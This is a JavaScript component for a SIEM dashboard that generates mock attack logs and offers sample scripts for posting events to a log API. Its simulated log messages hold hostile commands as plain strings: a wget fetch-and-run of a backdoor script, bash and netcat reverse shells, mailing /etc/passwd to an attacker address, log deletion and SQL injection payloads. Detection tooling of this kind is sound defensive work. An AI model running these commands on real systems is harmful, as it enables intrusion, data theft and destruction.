/**
 * Mini SIEM Sensor Agent Simulator
 * Generates mock attack logs and provides instruction cards/commands
 * to ingest real logs via external REST API.
 */

export class SensorAgentPanel {
  constructor(container, options = {}) {
    this.container = container;
    this.onLogsGenerated = options.onLogsGenerated || (() => {});
    
    this.isSimulating = false;
    this.simInterval = null;
    this.simScenario = 'normal';

    // Lists of mock IPs, hosts, and queries
    this.ips = [
      '198.51.100.4', '203.0.113.195', '185.190.140.23', '91.220.101.42',
      '45.227.254.10', '103.88.22.45', '77.247.110.12', '162.243.10.88'
    ];

    this.normalIps = [
      '192.168.1.15', '192.168.1.22', '10.0.1.5', '10.0.1.102', '172.16.88.4'
    ];

    this.render();
  }

  render() {
    this.el = document.createElement('div');
    this.el.className = 'page-view fade-in';
    this.el.id = 'page-sensors';

    // Get current Vercel URL or default to localhost
    const hostUrl = window.location.origin;

    this.el.innerHTML = `
      <div class="charts-grid">
        <!-- Live Log Simulator -->
        <div class="card chart-wide">
          <div class="card-title">Cyber Attack Log Ingestion Simulator</div>
          
          <div style="display:flex; flex-direction:column; gap:20px;">
            <div>
              <label class="detail-label" style="display:block; margin-bottom:8px;">Attack Vector Scenario</label>
              <select id="sim-scenario-select" class="select-input" style="width:100%;">
                <option value="normal">Normal Log Activity (Web/DB queries)</option>
                <option value="bruteforce">SSH Brute Force Attack (Password Spraying)</option>
                <option value="sqli">SQL Injection Vulnerability Probe</option>
                <option value="ddos">SYN Flood DDoS Anomaly (High EPS Spike)</option>
                <option value="rce">RCE (Remote Code Execution Shell Command)</option>
              </select>
            </div>

            <div style="display:flex; gap:16px; align-items:center;">
              <button id="btn-toggle-sim" class="btn btn-primary" style="flex:1; justify-content:center;">
                Start Simulation Stream
              </button>
              <span id="sim-indicator" style="display:none; align-items:center; gap:8px;">
                <span class="status-dot pulse" style="background-color:var(--color-critical); box-shadow: 0 0 10px rgba(255,0,84,0.5);"></span>
                <span style="font-size:0.85rem; color:var(--text-secondary);" id="sim-indicator-text">Simulating...</span>
              </span>
            </div>

            <div class="detail-payload" style="background:rgba(6,6,12,0.9); height:150px; overflow-y:auto;" id="sim-terminal">
<span style="color:var(--text-muted);">[Sensor Agent Terminal Booted - Ingestion Node Ready]</span>
</div>
          </div>
        </div>

        <!-- External Collector Config -->
        <div class="card chart-narrow">
          <div class="card-title">Real REST Log Collector</div>
          <div style="display:flex; flex-direction:column; gap:12px; font-size:0.85rem;">
            <p style="color:var(--text-secondary); line-height:1.4;">
              This dashboard is equipped with an active serverless log collection API. You can stream real logs from external devices using HTTP POST.
            </p>
            
            <div style="margin-top:10px;">
              <span class="detail-label">Endpoint URL</span>
              <div class="terminal-text" style="color:var(--accent-cyan); word-break:break-all; padding:6px; background:#040408; border-radius:4px; border:1px solid var(--border-glow); margin-top:4px;">
                ${hostUrl}/api/logs
              </div>
            </div>
          </div>
        </div>
      </div>

      <!-- Copyable Ingestion Commands -->
      <div class="card" style="margin-top:24px;">
        <div class="card-title">Log Collector Ingestion Scripts</div>
        <div style="display:flex; flex-direction:column; gap:20px;">
          <!-- Bash cURL Instructions -->
          <div>
            <span class="detail-label" style="font-weight:600; color:var(--text-primary);">Option 1: Bash cURL Command (Instant Ingestion)</span>
            <p style="font-size:0.8rem; color:var(--text-secondary); margin-bottom:8px;">Execute this in your terminal to dispatch a log to the dashboard:</p>
            <div class="curl-instruction">
              <button class="curl-copy-btn" id="btn-copy-curl">Copy Code</button>
              <pre class="terminal-text" id="curl-code-block" style="color:var(--accent-cyan); white-space:pre-wrap; font-size:0.8rem;">curl -X POST ${hostUrl}/api/logs \\
  -H "Content-Type: application/json" \\
  -d '{"message": "Gateway firewall blocked suspicious scan on port 445", "sourceIP": "203.0.113.88", "service": "edge_firewall", "level": "WARN"}'</pre>
            </div>
          </div>

          <!-- Python Automation Script -->
          <div>
            <span class="detail-label" style="font-weight:600; color:var(--text-primary);">Option 2: Python Log Agent Script (Continuous Monitoring)</span>
            <p style="font-size:0.8rem; color:var(--text-secondary); margin-bottom:8px;">Save this script locally and execute it. It will generate and POST security events into your dashboard in real-time:</p>
            <div class="curl-instruction">
              <button class="curl-copy-btn" id="btn-copy-py">Copy Code</button>
              <pre class="terminal-text" id="py-code-block" style="color:var(--text-secondary); font-size:0.75rem; overflow-x:auto;">import time, requests, random

ENDPOINT = "${hostUrl}/api/logs"
SERVICES = ["auth_service", "web_server", "db_engine", "vpn_gateway"]
LEVELS = ["INFO", "WARN", "ERROR"]

# Custom attack events to trigger ML alerts
ATTACKS = [
    {"message": "Failed password for root from 185.190.140.23 port 22 ssh2", "service": "auth_service", "level": "WARN", "sourceIP": "185.190.140.23"},
    {"message": "GET /index.php?id=1%20UNION%20SELECT%20username,password%20FROM%20users", "service": "web_server", "level": "ERROR", "sourceIP": "203.0.113.195"},
    {"message": "chmod +x /tmp/malicious.sh; /tmp/malicious.sh", "service": "system_kernel", "level": "CRITICAL", "sourceIP": "91.220.101.42"}
]

print("[*] Starting SIEM Sensor Agent. Streaming logs to:", ENDPOINT)
while True:
    # 85% normal traffic, 15% threat attacks
    if random.random() > 0.85:
        payload = random.choice(ATTACKS)
    else:
        payload = {
            "message": f"User session verification successful for user_id={random.randint(100, 999)}",
            "service": random.choice(SERVICES),
            "level": "INFO",
            "sourceIP": f"192.168.1.{random.randint(10, 250)}"
        }
    
    try:
        r = requests.post(ENDPOINT, json=payload, timeout=5)
        print(f"[+] Dispatched log event: {payload['message'][:40]}... Status: {r.status_code}")
    except Exception as e:
        print("[-] Connection failure:", e)
        
    time.sleep(random.uniform(2, 5))
</pre>
            </div>
          </div>
        </div>
      </div>
    `;

    this.container.appendChild(this.el);
    this.initEventListeners();
  }

  initEventListeners() {
    const toggleBtn = document.getElementById('btn-toggle-sim');
    const selectSim = document.getElementById('sim-scenario-select');
    const terminal = document.getElementById('sim-terminal');
    const ind = document.getElementById('sim-indicator');
    const indText = document.getElementById('sim-indicator-text');
    const copyCurl = document.getElementById('btn-copy-curl');
    const copyPy = document.getElementById('btn-copy-py');

    selectSim.addEventListener('change', (e) => {
      this.simScenario = e.target.value;
      if (this.isSimulating) {
        indText.innerText = `Simulating ${this.simScenario.toUpperCase()}...`;
      }
    });

    toggleBtn.addEventListener('click', () => {
      if (this.isSimulating) {
        this.stopSimulation();
      } else {
        this.startSimulation();
      }
    });

    copyCurl.addEventListener('click', () => {
      const code = document.getElementById('curl-code-block').innerText;
      navigator.clipboard.writeText(code);
      copyCurl.innerText = 'Copied!';
      setTimeout(() => copyCurl.innerText = 'Copy Code', 2000);
    });

    copyPy.addEventListener('click', () => {
      const code = document.getElementById('py-code-block').innerText;
      navigator.clipboard.writeText(code);
      copyPy.innerText = 'Copied!';
      setTimeout(() => copyPy.innerText = 'Copy Code', 2000);
    });
  }

  startSimulation() {
    const toggleBtn = document.getElementById('btn-toggle-sim');
    const ind = document.getElementById('sim-indicator');
    const indText = document.getElementById('sim-indicator-text');
    const terminal = document.getElementById('sim-terminal');

    this.isSimulating = true;
    toggleBtn.innerText = 'Stop Simulation Stream';
    toggleBtn.classList.remove('btn-primary');
    toggleBtn.classList.add('btn-danger');
    ind.style.display = 'inline-flex';
    indText.innerText = `Simulating ${this.simScenario.toUpperCase()}...`;

    terminal.innerHTML += `<div style="color:var(--color-normal);">[+] Log stream simulation connection established.</div>`;
    terminal.scrollTop = terminal.scrollHeight;

    // Simulation loop
    let ticks = 0;
    this.simInterval = setInterval(() => {
      ticks++;
      const logs = this.generateScenarioLogs(this.simScenario, ticks);
      this.onLogsGenerated(logs);
      
      // Print to simulated terminal screen
      logs.forEach(log => {
        const time = new Date(log.timestamp).toLocaleTimeString();
        let color = 'var(--text-secondary)';
        if (log.level === 'WARN') color = 'var(--color-warn)';
        else if (log.level === 'ERROR') color = 'var(--color-error)';
        else if (log.level === 'CRITICAL') color = 'var(--color-critical)';

        terminal.innerHTML += `<div><span style="color:var(--text-muted); font-size:0.75rem;">[${time}]</span> <span style="color:${color}; font-size:0.75rem;">[${log.level}] [${log.sourceIP}] ${log.message}</span></div>`;
      });
      
      // Limit terminal lines
      if (terminal.children.length > 50) {
        terminal.removeChild(terminal.firstChild);
      }
      terminal.scrollTop = terminal.scrollHeight;
    }, this.simScenario === 'ddos' ? 120 : 1000); // Super fast under DDoS scenario!
  }

  stopSimulation() {
    const toggleBtn = document.getElementById('btn-toggle-sim');
    const ind = document.getElementById('sim-indicator');
    const terminal = document.getElementById('sim-terminal');

    this.isSimulating = false;
    clearInterval(this.simInterval);
    toggleBtn.innerText = 'Start Simulation Stream';
    toggleBtn.classList.remove('btn-danger');
    toggleBtn.classList.add('btn-primary');
    ind.style.display = 'none';

    terminal.innerHTML += `<div style="color:var(--text-muted);">[-] Log stream simulation disconnected.</div>`;
    terminal.scrollTop = terminal.scrollHeight;
  }

  generateScenarioLogs(scenario, tickCount) {
    const logs = [];
    const timestamp = new Date().toISOString();

    const randomNormalIP = () => this.normalIps[Math.floor(Math.random() * this.normalIps.length)];
    const randomAttackerIP = () => this.ips[tickCount % this.ips.length];

    if (scenario === 'normal') {
      const services = ['web_server', 'db_engine', 'auth_service', 'vpn_gateway'];
      const messages = [
        `GET /static/css/index.css HTTP/1.1 200 - Chrome`,
        `GET /api/v1/user/profile HTTP/1.1 200 - OK`,
        `SQL Query Executed: SELECT username, email FROM users WHERE active = 1`,
        `VPN session heart-beat response - User 'kanil' authenticated`,
        `GET /favicon.ico HTTP/1.1 304 - Not Modified`,
        `Successful auth handshake completed on port 443`,
        `Local system service health check success: 100% operational`
      ];

      logs.push({
        timestamp,
        sourceIP: randomNormalIP(),
        service: services[tickCount % services.length],
        message: messages[tickCount % messages.length],
        level: 'INFO'
      });
    } 
    else if (scenario === 'bruteforce') {
      const attackerIP = randomAttackerIP();
      
      // Generate failed logins rapidly, then a successful login
      if (tickCount % 6 < 5) {
        logs.push({
          timestamp,
          sourceIP: attackerIP,
          service: 'auth_service',
          message: `ssh2: authentication failure for user admin from ${attackerIP} port ${5400 + tickCount} ssh2`,
          level: 'WARN'
        });
      } else {
        logs.push({
          timestamp,
          sourceIP: attackerIP,
          service: 'auth_service',
          message: `ssh2: accepted password for root from ${attackerIP} port ${5400 + tickCount} ssh2`,
          level: 'CRITICAL' // Critical security warning: brute force succeeded!
        });
      }
    } 
    else if (scenario === 'sqli') {
      const attackerIP = randomAttackerIP();
      const payloads = [
        `GET /product.php?id=1%20UNION%20SELECT%201,username,password%20FROM%20users`,
        `GET /login.php?user=admin'%20OR%20'1'='1&pass=any`,
        `SQL Query failed: SELECT * FROM products WHERE id = '1' AND 'a'='a' --`,
        `GET /vulnerabilities/sqli/?id=%27+UNION+SELECT+null%2C+schema_name+FROM+information_schema.schemata+--+&Submit=Submit`,
        `POST /auth/login query payload: ' OR 'x'='x`
      ];

      logs.push({
        timestamp,
        sourceIP: attackerIP,
        service: 'db_engine',
        message: payloads[tickCount % payloads.length],
        level: 'ERROR'
      });
    } 
    else if (scenario === 'ddos') {
      // Rapid logs from the same IP
      const attackerIP = '185.220.101.99';
      logs.push({
        timestamp,
        sourceIP: attackerIP,
        service: 'web_server',
        message: `TCP SYN Flood request received on interface eth0 - packet flag SYN`,
        level: 'WARN'
      });
    } 
    else if (scenario === 'rce') {
      const attackerIP = randomAttackerIP();
      const commands = [
        `System execution block: cd /tmp; wget http://malicious.org/backdoor.sh; chmod +x backdoor.sh; ./backdoor.sh`,
        `Failed shell access trigger: rm -rf /var/log/nginx/*`,
        `Terminal execution: bash -i >& /dev/tcp/203.0.113.4/9001 0>&1`,
        `System kernel command warning: cat /etc/passwd | mail -s "exfiltrate" hacker@attacker.net`,
        `Process spawning alarm: nc -e /bin/sh 185.190.140.23 4444`
      ];

      logs.push({
        timestamp,
        sourceIP: attackerIP,
        service: 'system_kernel',
        message: commands[tickCount % commands.length],
        level: 'CRITICAL'
      });
    }

    return logs;
  }
}
export default SensorAgentPanel;
